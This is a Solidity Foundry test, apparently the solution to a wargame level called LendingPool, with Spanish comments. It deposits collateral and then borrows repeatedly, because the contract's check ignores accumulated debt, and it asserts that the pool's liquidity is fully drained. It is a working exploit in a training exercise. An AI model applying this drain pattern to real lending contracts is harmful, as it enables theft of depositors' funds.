// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/LendingPool.sol";

contract LendingPoolTest is Test {
    LendingPool level;

    function setUp() public {
        level = new LendingPool(); // mintea colateral al tx.origin
    }

    function test_Exploit() public {
        address player = tx.origin;
        TestToken col = level.collateral();
        TestToken usd = level.debtToken();
        uint256 pool = usd.balanceOf(address(level));

        vm.startPrank(player, player);
        uint256 colBal = col.balanceOf(player); // 100
        col.approve(address(level), type(uint256).max);
        level.depositCollateral(colBal);
        // Con 100 de colateral pedimos 100 repetidamente: el check ignora la deuda acumulada.
        while (usd.balanceOf(address(level)) > 0) {
            uint256 want = colBal;
            if (want > usd.balanceOf(address(level))) want = usd.balanceOf(address(level));
            level.borrow(want);
        }
        vm.stopPrank();

        assertEq(usd.balanceOf(address(level)), 0, "liquidez no vaciada");
        assertEq(usd.balanceOf(player), pool, "no nos llevamos la liquidez");
        assertGt(level.debtOf(player), level.collateralOf(player), "no quedamos infracolateralizados");
    }
}
